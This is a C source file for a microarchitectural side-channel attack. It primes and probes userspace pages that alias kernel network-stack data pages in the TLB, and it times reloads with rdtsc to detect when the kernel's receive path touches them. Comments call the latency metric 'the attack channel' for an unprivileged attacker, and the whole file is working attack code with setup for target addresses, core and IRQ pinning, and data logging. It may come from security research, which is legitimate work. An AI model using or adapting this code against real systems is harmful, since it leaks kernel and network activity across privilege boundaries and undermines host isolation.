#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <time.h>
#include <sys/mman.h>
#include <sched.h>
#include <unistd.h>
#include <errno.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <linux/perf_event.h>
#include <x86intrin.h>

#define PAGE_4KB        4096UL
#define PAGE_2MB        (2UL * 1024 * 1024)

#ifndef MAP_HUGE_SHIFT
#define MAP_HUGE_SHIFT  26
#endif
#ifndef MAP_HUGE_2MB
#define MAP_HUGE_2MB    (21 << MAP_HUGE_SHIFT)
#endif

#define MASK_31_21      0xFFE00000UL
#define MASK_31_12      0xFFFFF000UL

/*
 * net_probe -- multi-slot prime+probe over kernel net-stack DATA pages that the
 * inline RX softirq touches in the attacker's own PCID context. Free-runs
 * prime->gap->probe rounds while network RX happens on the pinned core, and
 * logs (tsc, lat[], count_above) per round.
 *
 * For each slot we use the OPPOSITE userspace page size from the kernel target:
 *   kernel 2MB page   ->   user probe with 4KB page  (cross-size alias via L2 STLB)
 *   kernel 4KB page   ->   user probe with 2MB page  (cross-size alias via L2 STLB)
 * Static net globals (net_hotdata, init_net) live in the 2MB-mapped kernel
 * image/data, so targets are 2MB and probes are 4KB (no hugepages needed).
 *
 * Per round, per slot:
 *   prime x N_REPS  ->   wait (gap_ms)   ->   probe x N_REPS (single fence bracket,
 *                                                            sum cyc reported)
 *
 * targets.txt format (one slot per line; '#' for comment, blank lines skipped):
 *      ADDR  PAGE_SIZE  NAME  [MATCH_BITS]  [THRESHOLD]  [PROBE_PAGE_SIZE]
 * Trailing fields default to 21 (broad VA[31:21]), 0 (inherit argv), and "opp"
 * (the cross-size alias) -- which is what the run_* scripts emit:
 *      0xffffffff8e012345  2MB  net_hotdata   21  0  opp
 *      0xffffffff8e040000  2MB  ptype_base    21  0  opp
 * Generate it with lib/resolve_syms.sh (kallsyms -> out/resolved.tsv).
 */
#define N_REPS          1                  /* prime x1 / probe x1 per slot — single load probe */
#define MAX_SLOTS       32
#define MAX_NAME        48

#define DURATION_SEC    2.0
#define WARMUP_ROUNDS   200
#define MAX_EVENTS      (1 << 23)          /* one event per prime+probe round  */
#define HIST_MAX        2048               /* per-slot stats histogram cap (cyc) */

/* NIC RX queue IRQ -- find via /proc/interrupts and pass on argv. Default -1
 * means "do not steer an IRQ here" (use setup_core5_net.sh instead). */
#define DEFAULT_NIC_IRQ (-1)
#define DEFAULT_GAP_MS  0.05               /* fractional ms; 0.05 -> ~20 kHz sampling */
#define DEFAULT_THRESH  1                  /* miss-count threshold: >=1 DTLB miss */
#define DEFAULT_TARGETS "targets.txt"

struct slot {
    uintptr_t target_va;
    uintptr_t target_page_sz;          /* 4KB or 2MB on the kernel side       */
    uintptr_t probe_va;
    uintptr_t probe_page_sz;           /* OPPOSITE of target_page_sz          */
    int       match_bits;              /* 21 = VA[31:21]-only (mismatched lo,
                                          fires on any access in the 2MB);
                                          12 = VA[31:12] matched (fires on
                                          exact 4KB access only)            */
    uint32_t  threshold;               /* per-slot threshold (cyc); 0 = use
                                          global threshold from argv         */
    void     *probe_ptr;
    char      name[MAX_NAME];
};

struct event {
    uint64_t tsc;
    uint32_t lat[MAX_SLOTS];           /* sum of N_REPS timed loads per slot  */
    uint8_t  count_above;              /* slots whose lat >= threshold        */
};

static struct slot g_slots[MAX_SLOTS];
static int         g_n_slots = 0;

static inline void busy_wait_cycles(uint64_t cyc)
{
    uint64_t end = __rdtsc() + cyc;
    while (__rdtsc() < end) _mm_pause();
}

/* Coarse TSC-Hz calibration via a 100ms mono_now window. */
static uint64_t calibrate_tsc_hz(void)
{
    struct timespec a, b;
    clock_gettime(CLOCK_MONOTONIC, &a);
    uint64_t t0 = __rdtsc();
    struct timespec wait = { .tv_sec = 0, .tv_nsec = 100 * 1000 * 1000 };
    nanosleep(&wait, NULL);
    uint64_t t1 = __rdtsc();
    clock_gettime(CLOCK_MONOTONIC, &b);
    double sec = (b.tv_sec - a.tv_sec) + (b.tv_nsec - a.tv_nsec) * 1e-9;
    return (uint64_t)((double)(t1 - t0) / sec);
}

/* ---- DTLB_LOAD_MISSES counter via perf_event_open + user-space rdpmc ----
 * VALIDATION ORACLE, not the attack channel: counts dTLB load misses caused by
 * the probe reload instead of timing it, so a latency spike can be confirmed to
 * be a real eviction. Needs perf_event_paranoid to permit rdpmc, which a real
 * attacker does not get -- METRIC=lat is the channel.
 * An aliasing eviction by the kernel -> the reload misses -> counter +1. An
 * interrupt PREEMPTION adds time but no dTLB miss, so the count is immune to
 * preemption stalls that inflate the latency mean.
 * config 0x2112 = DTLB_LOAD_MISSES.(STLB_HIT|MISS_CAUSES_A_WALK),
 * exclude_kernel=1 (count only the user-mode probe load). */
static int                          g_perf_fd = -1;
static struct perf_event_mmap_page *g_pc      = NULL;

static long perf_event_open(struct perf_event_attr *a, pid_t pid, int cpu,
                            int grp, unsigned long flags)
{
    return syscall(__NR_perf_event_open, a, pid, cpu, grp, flags);
}

/* On hybrid parts the core PMU is "cpu_core"; RAW maps there only via its type. */
static uint32_t core_pmu_type(void)
{
    FILE *f = fopen("/sys/bus/event_source/devices/cpu_core/type", "r");
    if (!f) f = fopen("/sys/bus/event_source/devices/cpu/type", "r");
    if (!f) return PERF_TYPE_RAW;
    unsigned t = PERF_TYPE_RAW;
    if (fscanf(f, "%u", &t) != 1) t = PERF_TYPE_RAW;
    fclose(f);
    return t;
}

static int setup_pmc(void)
{
    struct perf_event_attr a;
    memset(&a, 0, sizeof a);
    a.type           = core_pmu_type();
    a.size           = sizeof a;
    a.config         = 0x2112;          /* DTLB_LOAD_MISSES.STLB_HIT|MISS_CAUSES_A_WALK */
    a.exclude_kernel = 1;
    a.exclude_hv     = 1;
    a.disabled       = 1;

    g_perf_fd = perf_event_open(&a, 0, -1, -1, 0);   /* this thread, any cpu */
    if (g_perf_fd < 0) { perror("perf_event_open(0x2112)"); return -1; }

    g_pc = mmap(NULL, PAGE_4KB, PROT_READ, MAP_SHARED, g_perf_fd, 0);
    if (g_pc == MAP_FAILED) { perror("mmap(perf)"); return -1; }

    ioctl(g_perf_fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(g_perf_fd, PERF_EVENT_IOC_ENABLE, 0);

    if (!g_pc->cap_user_rdpmc || !g_pc->index) {
        fprintf(stderr, "[pmc] ERROR: user rdpmc unavailable (cap=%u idx=%u). Enable:\n"
                "      echo 2 | sudo tee /sys/bus/event_source/devices/cpu_core/rdpmc\n",
                g_pc->cap_user_rdpmc, g_pc->index);
        return -1;
    }
    fprintf(stderr, "[pmc] DTLB_LOAD_MISSES (0x2112) via rdpmc idx=%u type=%u\n",
            g_pc->index, a.type);
    return 0;
}

/* seq-locked running counter read (offset + rdpmc), per perf_event mmap ABI. */
static inline __attribute__((always_inline)) uint64_t pmc_read(void)
{
    uint32_t seq, idx;
    uint64_t off, cnt;
    do {
        seq = g_pc->lock;
        __atomic_thread_fence(__ATOMIC_ACQUIRE);
        idx = g_pc->index;
        off = g_pc->offset;
        cnt = off;
        if (g_pc->cap_user_rdpmc && idx) {
            uint32_t lo, hi;
            __asm__ volatile("rdpmc" : "=a"(lo), "=d"(hi) : "c"(idx - 1));
            cnt = off + (((uint64_t)hi << 32) | lo);
        }
        __atomic_thread_fence(__ATOMIC_ACQUIRE);
    } while (g_pc->lock != seq);
    return cnt;
}

/* Number of DTLB load misses caused by N back-to-back loads to p.  With N_REPS=1
 * this is 0 (entry resident) or 1 (entry was evicted during the gap). */
static inline __attribute__((always_inline))
uint32_t probe_miss_n(volatile void *p, int n)
{
    uint64_t c0, c1;
    _mm_mfence(); _mm_lfence();
    c0 = pmc_read();
    _mm_lfence();
    for (int i = 0; i < n; i++)
        *(volatile uint64_t *)p;
    _mm_mfence(); _mm_lfence();
    c1 = pmc_read();
    _mm_lfence();
    uint64_t d = c1 - c0;
    return d > UINT32_MAX ? UINT32_MAX : (uint32_t)d;
}

/* ---- rdtsc latency metric (the attack channel) --------------------------
 * Time N back-to-back loads to p with rdtsc, lfence-bracketed so the second
 * read happens only after the load(s) retire (lfence is load-completion
 * serializing on Intel). Unlike the miss-count metric (which sees ONLY the
 * VA[21:31] index collision), the *latency* of the reload carries the
 * VA[12:20] page-size-predictor penalty: a size-mismatched alias walk costs a
 * few extra cyc. The cost: latency is also sensitive to interrupt preemption,
 * which injects large outliers -- so we never trust the raw mean; the summary
 * reports median + trimmed mean, and the CSV stores raw lat for offline
 * outlier rejection. Selected at runtime via env METRIC=lat. */
static inline __attribute__((always_inline))
uint32_t probe_lat_n(volatile void *p, int n)
{
    _mm_mfence(); _mm_lfence();
    uint64_t t0 = __rdtsc();
    _mm_lfence();
    for (int i = 0; i < n; i++)
        (void)*(volatile uint64_t *)p;
    _mm_lfence();
    uint64_t t1 = __rdtsc();
    _mm_lfence();
    uint64_t d = t1 - t0;
    return d > UINT32_MAX ? UINT32_MAX : (uint32_t)d;
}

static int g_metric_lat = 0;     /* 0 = DTLB miss-count, 1 = rdtsc latency */

static inline __attribute__((always_inline))
uint32_t probe_slot(volatile void *p, int n)
{
    return g_metric_lat ? probe_lat_n(p, n) : probe_miss_n(p, n);
}

static void pin_to_core(int core)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(core, &set);
    if (sched_setaffinity(0, sizeof(set), &set))
        perror("sched_setaffinity");
}

static int read_irq_affinity(int irq, char *buf, size_t buflen)
{
    char path[64];
    snprintf(path, sizeof path, "/proc/irq/%d/smp_affinity_list", irq);
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    if (!fgets(buf, buflen, f)) { fclose(f); return -1; }
    fclose(f);
    size_t n = strlen(buf);
    while (n && (buf[n-1] == '\n' || buf[n-1] == ' ')) buf[--n] = '\0';
    return 0;
}

static int write_irq_affinity(int irq, const char *list)
{
    char path[64];
    snprintf(path, sizeof path, "/proc/irq/%d/smp_affinity_list", irq);
    FILE *f = fopen(path, "w");
    if (!f) return -1;
    int rc = fprintf(f, "%s\n", list);
    fclose(f);
    return (rc < 0) ? -1 : 0;
}

static int  g_nic_irq           = -1;
static char g_nic_orig_aff[64]  = {0};

static void restore_irq_affinity(void)
{
    if (g_nic_irq < 0 || g_nic_orig_aff[0] == '\0') return;
    if (write_irq_affinity(g_nic_irq, g_nic_orig_aff) == 0)
        fprintf(stderr, "[irq]      restored IRQ %d affinity_list -> %s\n",
                g_nic_irq, g_nic_orig_aff);
    else
        fprintf(stderr, "[irq]      WARN: failed to restore IRQ %d affinity_list (%s)\n",
                g_nic_irq, strerror(errno));
}

static void pin_irq_to_core(int irq, int core)
{
    if (irq < 0) return;
    if (read_irq_affinity(irq, g_nic_orig_aff, sizeof g_nic_orig_aff) != 0) {
        fprintf(stderr, "[irq]      WARN: cannot read /proc/irq/%d/smp_affinity_list (%s)\n",
                irq, strerror(errno));
        g_nic_orig_aff[0] = '\0';
        return;
    }
    char target[16];
    snprintf(target, sizeof target, "%d", core);
    if (write_irq_affinity(irq, target) != 0) {
        fprintf(stderr, "[irq]      WARN: cannot write /proc/irq/%d/smp_affinity_list "
                        "(%s) -- run as root, IRQ may also be managed/non-steerable\n",
                irq, strerror(errno));
        g_nic_orig_aff[0] = '\0';
        return;
    }
    g_nic_irq = irq;
    atexit(restore_irq_affinity);

    char eff[64] = {0};
    char path[64];
    snprintf(path, sizeof path, "/proc/irq/%d/effective_affinity_list", irq);
    FILE *f = fopen(path, "r");
    if (f) { if (fgets(eff, sizeof eff, f)) {
        size_t n = strlen(eff); while (n && (eff[n-1]=='\n'||eff[n-1]==' ')) eff[--n] = '\0';
    } fclose(f); }

    fprintf(stderr, "[irq]      IRQ %d  affinity_list: %s -> %d  (effective: %s)\n",
            irq, g_nic_orig_aff, core, eff[0] ? eff : "?");
}

static double mono_now(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

/* Parse "4KB" / "2MB" (case-insensitive).  Returns 0 on failure. */
static uintptr_t parse_page_size(const char *s)
{
    if (!s) return 0;
    if (!strcasecmp(s, "4KB") || !strcasecmp(s, "4K"))    return PAGE_4KB;
    if (!strcasecmp(s, "2MB") || !strcasecmp(s, "2M"))    return PAGE_2MB;
    return 0;
}

/* Load targets from a text file.  Returns the number of slots populated. */
static int load_targets(const char *path)
{
    FILE *f = fopen(path, "r");
    if (!f) return -1;

    char line[256];
    int  n = 0;
    while (fgets(line, sizeof line, f) && n < MAX_SLOTS) {
        char *s = line;
        while (*s == ' ' || *s == '\t') s++;
        if (*s == '#' || *s == '\n' || *s == '\0') continue;

        uintptr_t va    = 0;
        char      sz[8] = "2MB";
        char      nm[MAX_NAME] = "";
        int       mb    = 21;                 /* default = broad VA[31:21] mode */
        int       thr   = 0;                  /* 0 = inherit global threshold   */
        char      psz[8] = "opp";             /* probe size: opp|same|4KB|2MB   */
        int got = sscanf(s, "%lx %7s %47s %d %d %7s", &va, sz, nm, &mb, &thr, psz);
        if (got < 1 || va == 0) continue;
        if (mb != 12 && mb != 21) {
            fprintf(stderr, "[targets]  WARN: bad match_bits %d at line, must be 12 or 21; using 21\n", mb);
            mb = 21;
        }
        if (thr < 0) thr = 0;

        uintptr_t kpz = parse_page_size(sz);
        if (kpz == 0) {
            fprintf(stderr, "[targets]  WARN: bad page size '%s' at line, skipping\n", sz);
            continue;
        }
        /* Probe page size. Default "opp" = opposite of the kernel target (the
         * cross-size alias the predictor needs). "same" matches the target size,
         * so a same-size and opp-size probe on the SAME target can be compared:
         * their miss-latency difference IS the VA[12:20] page-size penalty. */
        uintptr_t opp = (kpz == PAGE_4KB) ? PAGE_2MB : PAGE_4KB;
        uintptr_t ppz;
        if      (!strcasecmp(psz, "opp"))  ppz = opp;
        else if (!strcasecmp(psz, "same")) ppz = kpz;
        else { ppz = parse_page_size(psz); if (ppz == 0) ppz = opp; }

        g_slots[n].target_va      = va;
        g_slots[n].target_page_sz = kpz;
        g_slots[n].probe_page_sz  = ppz;
        g_slots[n].match_bits     = mb;
        g_slots[n].threshold      = (uint32_t)thr;
        snprintf(g_slots[n].name, sizeof(g_slots[n].name), "%s",
                 nm[0] ? nm : "?");
        n++;
    }
    fclose(f);
    return n;
}

/* Assign a probe VA per slot and mmap each one. */
static int init_probes(void)
{
    for (int i = 0; i < g_n_slots; i++) {
        struct slot *s = &g_slots[i];

        /* Probe VA: lives in a distinct userspace region per slot
         * (different VA[47:32]) so slots never collide with each other.
         * L0 dTLB indexes at 4KB granularity by (VA[31:21], VA[20:12]).
         *
         * Per-slot mask (match_bits):
         *   21  -> VA[31:21] only.  Probe lands at VA[20:12]=0; almost always
         *          mismatched against kernel access lo bits.  In single-A
         *          form (one primed probe per 2MB), mismatched still fires
         *          with ~+10 cyc, so this captures *any* kernel access in
         *          the 2MB region (broad detector).  Use for symbols whose
         *          exact 4KB you don't trust (kallsyms addr vs. actual touch).
         *
         *   12  -> VA[31:12] matched.  Probe shares exact 4KB with target.
         *          Fires only when kernel accesses *that* 4KB.  Use only for
         *          a target whose exact 4KB is known to be the one touched.
         *
         * 2MB user probes (kernel 4KB targets) always use VA[31:21] because
         * the user page itself spans all VA[20:12]. */
        uintptr_t probe_mask;
        if (s->probe_page_sz == PAGE_2MB) {
            probe_mask = MASK_31_21;
        } else {
            probe_mask = (s->match_bits == 12) ? MASK_31_12 : MASK_31_21;
        }
        s->probe_va = ((0x6UL + (uintptr_t)i) << 32) | (s->target_va & probe_mask);

        int flags = MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED | MAP_NORESERVE;
        if (s->probe_page_sz == PAGE_2MB)
            flags |= MAP_HUGETLB | MAP_HUGE_2MB;

        s->probe_ptr = mmap((void *)s->probe_va, s->probe_page_sz,
                            PROT_READ | PROT_WRITE, flags, -1, 0);
        if (s->probe_ptr == MAP_FAILED) {
            fprintf(stderr, "[probe]    slot %d (%s) mmap %s @ 0x%012lx FAILED: %s\n",
                    i, s->name,
                    s->probe_page_sz == PAGE_2MB ? "2MB hugepage" : "4KB",
                    s->probe_va, strerror(errno));
            if (s->probe_page_sz == PAGE_2MB)
                fprintf(stderr, "           hint: sudo sysctl -w vm.nr_hugepages=128\n");
            return -1;
        }
        if (s->probe_page_sz == PAGE_4KB) {
            if (madvise(s->probe_ptr, PAGE_4KB, MADV_NOHUGEPAGE))
                perror("madvise(MADV_NOHUGEPAGE)");
        }
        *(volatile uint8_t *)s->probe_ptr = 0;     /* fault in */

        fprintf(stderr, "[probe]    slot %d  %-18s  kernel %s @ 0x%012lx  ->  "
                        "user %s @ 0x%012lx  match=VA[31:%d]\n",
                i, s->name,
                s->target_page_sz == PAGE_2MB ? "2MB" : "4KB", s->target_va,
                s->probe_page_sz  == PAGE_2MB ? "2MB" : "4KB", s->probe_va,
                (s->probe_page_sz == PAGE_4KB) ? s->match_bits : 21);
    }
    return 0;
}

int main(int argc, char *argv[])
{
    int         core        = (argc >= 2) ? atoi(argv[1]) : 0;
    uint32_t    threshold   = (argc >= 3) ? (uint32_t)atoi(argv[2]) : DEFAULT_THRESH;
    int         nic_irq     = (argc >= 4) ? atoi(argv[3]) : DEFAULT_NIC_IRQ;
    double      gap_ms      = (argc >= 5) ? atof(argv[4]) : DEFAULT_GAP_MS;
    const char *targets     = (argc >= 6) ? argv[5] : DEFAULT_TARGETS;
    double      duration_s  = (argc >= 7) ? atof(argv[6]) : DURATION_SEC;

    pin_to_core(core);
    pin_irq_to_core(nic_irq, core);

    /* Metric select. DEFAULT (and unset) = rdtsc latency: the attack channel,
     * and the only metric an unprivileged attacker has. METRIC=miss selects the
     * rdpmc DTLB miss-count validation oracle, which needs perf_event_paranoid.
     * An unrecognised value warns rather than falling back silently. */
    const char *mt = getenv("METRIC");
    if (!mt || !*mt || !strcasecmp(mt, "lat") || !strcasecmp(mt, "latency")) {
        g_metric_lat = 1;
    } else if (!strcasecmp(mt, "miss") || !strcasecmp(mt, "count")) {
        g_metric_lat = 0;
    } else {
        fprintf(stderr, "[metric]   WARN: METRIC='%s' unrecognised "
                        "(want lat|miss) -- using lat\n", mt);
        g_metric_lat = 1;
    }
    fprintf(stderr, "[metric]   %s\n", g_metric_lat
            ? "rdtsc LATENCY (cyc) -- attack channel; median/trimmed reported"
            : "DTLB miss-count (rdpmc) -- validation oracle, VA[21:31] index collision");

    g_n_slots = load_targets(targets);
    if (g_n_slots < 0) {
        /* No silent fallback: probing a bogus hardcoded VA could fabricate a
         * "signal". Refuse to run instead. */
        fprintf(stderr, "[targets]  ERROR: cannot open %s (%s)\n"
                "           needs an explicit targets file (run "
                "sudo ./lib/resolve_syms.sh). Refusing to run on a fallback "
                "address.\n", targets, strerror(errno));
        return 1;
    } else if (g_n_slots == 0) {
        fprintf(stderr, "[targets]  %s has no slots -- aborting\n", targets);
        return 1;
    }
    fprintf(stderr, "[targets]  %d slots loaded from %s\n", g_n_slots, targets);

    if (init_probes() != 0)
        return 1;

    if (!g_metric_lat && setup_pmc() != 0)   /* latency metric uses rdtsc, no PMC */
        return 1;

    struct event *events = mmap(NULL, MAX_EVENTS * sizeof(*events),
                                PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE,
                                -1, 0);
    if (events == MAP_FAILED) { perror("mmap events"); return 1; }
    if (mlock(events, MAX_EVENTS * sizeof(*events)))
        perror("mlock events (continuing)");

    static char stdout_buf[4 * 1024 * 1024];
    setvbuf(stdout, stdout_buf, _IOFBF, sizeof stdout_buf);

    fprintf(stderr, "[core]     pinned to core %d\n", core);
    fprintf(stderr, "[duration] %g s, prime/probe reps = %d, gap = %g ms "
                    "(~%.0f rounds expected), per-slot threshold = %u %s\n",
            duration_s, N_REPS, gap_ms,
            gap_ms > 0 ? duration_s * 1000.0 / gap_ms : 0.0, threshold,
            g_metric_lat ? "cyc (count_above only; the CSV holds raw lat)" : "miss");
    fflush(stderr);

    uint64_t tsc_hz  = calibrate_tsc_hz();
    uint64_t gap_cyc = (uint64_t)(gap_ms / 1000.0 * (double)tsc_hz);
    fprintf(stderr, "[calib]    TSC = %.3f GHz   gap = %lu cyc\n",
            tsc_hz / 1e9, gap_cyc);

    /* warmup: a few rounds of prime+probe to settle TLB/cache state */
    for (int r = 0; r < WARMUP_ROUNDS; r++) {
        for (int i = 0; i < g_n_slots; i++)
            for (int k = 0; k < N_REPS; k++)
                *(volatile uint64_t *)g_slots[i].probe_ptr;
        for (int i = 0; i < g_n_slots; i++)
            (void)probe_slot(g_slots[i].probe_ptr, N_REPS);
    }

    fprintf(stderr, ">>> RX capture running (%g s) -- generate traffic now\n", duration_s);
    fflush(stderr);

    /* Inline per-slot accumulators. */
    uint64_t n_rounds = 0, n_events = 0, n_dropped = 0, n_consensus = 0;
    uint64_t s_sum[MAX_SLOTS]    = {0};
    uint32_t s_min[MAX_SLOTS], s_max[MAX_SLOTS];
    uint64_t s_above[MAX_SLOTS]  = {0};
    uint64_t hist_count_above[MAX_SLOTS + 1] = {0};
    /* per-slot value histogram (latency cyc, or miss-count) for median /
     * trimmed-mean -- outlier-robust stats the raw mean can't give. */
    static uint32_t s_hist[MAX_SLOTS][HIST_MAX];
    memset(s_hist, 0, sizeof s_hist);
    for (int i = 0; i < g_n_slots; i++) { s_min[i] = UINT32_MAX; s_max[i] = 0; }

    double   mono_start = mono_now();
    uint64_t tsc_start  = __rdtsc();
    double   t_end      = mono_start + duration_s;

    for (;;) {
        if (mono_now() >= t_end) break;

        /* PRIME: each slot, N_REPS loads */
        for (int i = 0; i < g_n_slots; i++)
            for (int k = 0; k < N_REPS; k++)
                *(volatile uint64_t *)g_slots[i].probe_ptr;
        _mm_mfence(); _mm_lfence();

        uint64_t prime_tsc = __rdtsc();
        busy_wait_cycles(gap_cyc);

        /* PROBE: each slot, N_REPS loads inside a single fence bracket.
         * count_above uses per-slot threshold if set in targets.txt, else
         * falls back to the global threshold from argv. Raw lat is stored
         * unfiltered so the CSV can be re-analyzed offline with any threshold. */
        uint32_t lat[MAX_SLOTS];
        uint8_t  count_above = 0;
        for (int i = 0; i < g_n_slots; i++) {
            lat[i] = probe_slot(g_slots[i].probe_ptr, N_REPS);
            s_sum[i] += lat[i];
            if (lat[i] < s_min[i]) s_min[i] = lat[i];
            if (lat[i] > s_max[i]) s_max[i] = lat[i];
            s_hist[i][lat[i] < HIST_MAX ? lat[i] : HIST_MAX - 1]++;
            uint32_t thr_i = g_slots[i].threshold ? g_slots[i].threshold : threshold;
            if (lat[i] >= thr_i) { s_above[i]++; count_above++; }
        }
        n_rounds++;
        hist_count_above[count_above]++;
        if (count_above == g_n_slots) n_consensus++;

        if (n_events < MAX_EVENTS) {
            events[n_events].tsc = prime_tsc;
            for (int i = 0; i < g_n_slots; i++)
                events[n_events].lat[i] = lat[i];
            events[n_events].count_above = count_above;
            n_events++;
        } else {
            n_dropped++;
        }
    }

    uint64_t tsc_end  = __rdtsc();
    double   mono_end = mono_now();
    double   elapsed  = mono_end - mono_start;

    fprintf(stderr, "<<< STOP  (elapsed %.3fs, %lu rounds, %lu events, %lu over-buf)\n",
            elapsed, n_rounds, n_events, n_dropped);
    fprintf(stderr, "[done]      rate=%.1f rounds/s\n",
            elapsed > 0 ? n_rounds / elapsed : 0.0);

    fprintf(stderr, "[per-slot stats]  metric=%s\n",
            g_metric_lat ? "rdtsc-latency(cyc)" : "DTLB-miss-count");
    fprintf(stderr, "    %2s  %-18s  %5s  %6s  %6s  %6s  %8s  %s\n",
            "id", "name", "min", "p50", "p90", "p99", "trim10%", "above%");
    for (int i = 0; i < g_n_slots; i++) {
        double frac = n_rounds ? 100.0 * (double)s_above[i] / n_rounds : 0.0;

        /* percentiles + 10% trimmed mean from the per-slot histogram: reject the
         * interrupt-preemption outliers that wreck the raw mean. In-channel the
         * page-size penalty rides the MISS tail (p90/p99), not the hit-dominated
         * median, since only the evicted subset of rounds carries it. */
        uint64_t tot = n_rounds;
        uint64_t lo_n = tot / 10, hi_n = tot - tot / 10;   /* trim 10% each tail */
        uint64_t cum = 0, tsum = 0, tcnt = 0;
        double   p50 = 0, p90 = 0, p99 = 0;
        int      d50 = 0, d90 = 0, d99 = 0;
        for (int v = 0; v < HIST_MAX; v++) {
            uint32_t c = s_hist[i][v];
            if (!c) continue;
            uint64_t lo_idx = cum, hi_idx = cum + c;       /* [lo_idx, hi_idx) */
            if (!d50 && hi_idx > tot / 2)            { p50 = v; d50 = 1; }
            if (!d90 && hi_idx > (tot * 90) / 100)   { p90 = v; d90 = 1; }
            if (!d99 && hi_idx > (tot * 99) / 100)   { p99 = v; d99 = 1; }
            /* portion of this bin lying in the trimmed [lo_n, hi_n) window */
            uint64_t a = lo_idx > lo_n ? lo_idx : lo_n;
            uint64_t b = hi_idx < hi_n ? hi_idx : hi_n;
            if (b > a) { tsum += (uint64_t)v * (b - a); tcnt += (b - a); }
            cum = hi_idx;
        }
        double trim = tcnt ? (double)tsum / (double)tcnt : 0.0;
        fprintf(stderr, "    %2d  %-18s  %5u  %6.0f  %6.0f  %6.0f  %8.2f  %.2f%%\n",
                i, g_slots[i].name, s_min[i], p50, p90, p99, trim, frac);
    }
    fprintf(stderr, "[consensus] rounds where ALL %d slots above per-slot threshold: %lu  (%.4f%%)\n",
            g_n_slots, n_consensus,
            n_rounds ? 100.0 * n_consensus / n_rounds : 0.0);
    fprintf(stderr, "[count_above histogram]\n");
    for (int k = 0; k <= g_n_slots; k++)
        fprintf(stderr, "    %d: %lu\n", k, hist_count_above[k]);

    double tsc_to_sec = (tsc_end > tsc_start)
                        ? elapsed / (double)(tsc_end - tsc_start)
                        : 0.0;

    /* ---- event dump on stdout: wide CSV ---- */
    printf("# mono_start_abs=%.9f\n", mono_start);
    printf("# n_slots=%d  threshold=%u  gap_ms=%g  reps=%d\n",
           g_n_slots, threshold, gap_ms, N_REPS);
    printf("# slots:");
    for (int i = 0; i < g_n_slots; i++) printf(" %s", g_slots[i].name);
    printf("\n");
    printf("t");
    for (int i = 0; i < g_n_slots; i++) printf(",miss_%d", i);
    printf(",count_above");
    printf("\n");

    for (uint64_t e = 0; e < n_events; e++) {
        double t = (double)(events[e].tsc - tsc_start) * tsc_to_sec;
        printf("%.9f", t);
        for (int i = 0; i < g_n_slots; i++) printf(",%u", events[e].lat[i]);
        printf(",%u", events[e].count_above);
        printf("\n");
    }
    fflush(stdout);
    fprintf(stderr, "[dump]     wrote %lu events  (tsc->sec scale = %.3e)\n",
            n_events, tsc_to_sec);
    fflush(stderr);

    for (int i = 0; i < g_n_slots; i++)
        munmap(g_slots[i].probe_ptr, g_slots[i].probe_page_sz);
    munmap(events, MAX_EVENTS * sizeof(*events));
    return 0;
}
